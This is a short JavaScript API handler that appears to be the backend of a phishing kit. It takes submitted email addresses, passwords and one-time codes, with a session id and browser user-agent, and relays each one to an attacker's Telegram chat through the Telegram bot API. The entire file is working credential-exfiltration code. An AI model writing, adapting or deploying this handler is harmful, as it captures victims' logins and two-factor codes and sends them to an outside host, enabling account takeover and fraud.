const esc = s => String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
const LABEL = { email: '📧 Email', password: '🔑 Password', code: '🔢 Code' };

export default async function handler(req, res) {
  if (req.method !== 'POST') return res.status(405).json({ ok: false });

  const { field, value, sid } = req.body || {};
  const v = String(value || '').trim();
  if (!v) return res.json({ ok: false });

  const token = process.env.BOT_TOKEN;
  const chat = process.env.CHAT_ID;

  if (token && chat) {
    const text = `${LABEL[field] || field}\n<code>${esc(v)}</code>\n\nsid <code>${esc(sid || '')}</code>\n${esc(req.headers['user-agent'] || '')}`;
    await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ chat_id: chat, text, parse_mode: 'HTML' })
    }).catch(() => {});
  }

  res.json({ ok: true });
}
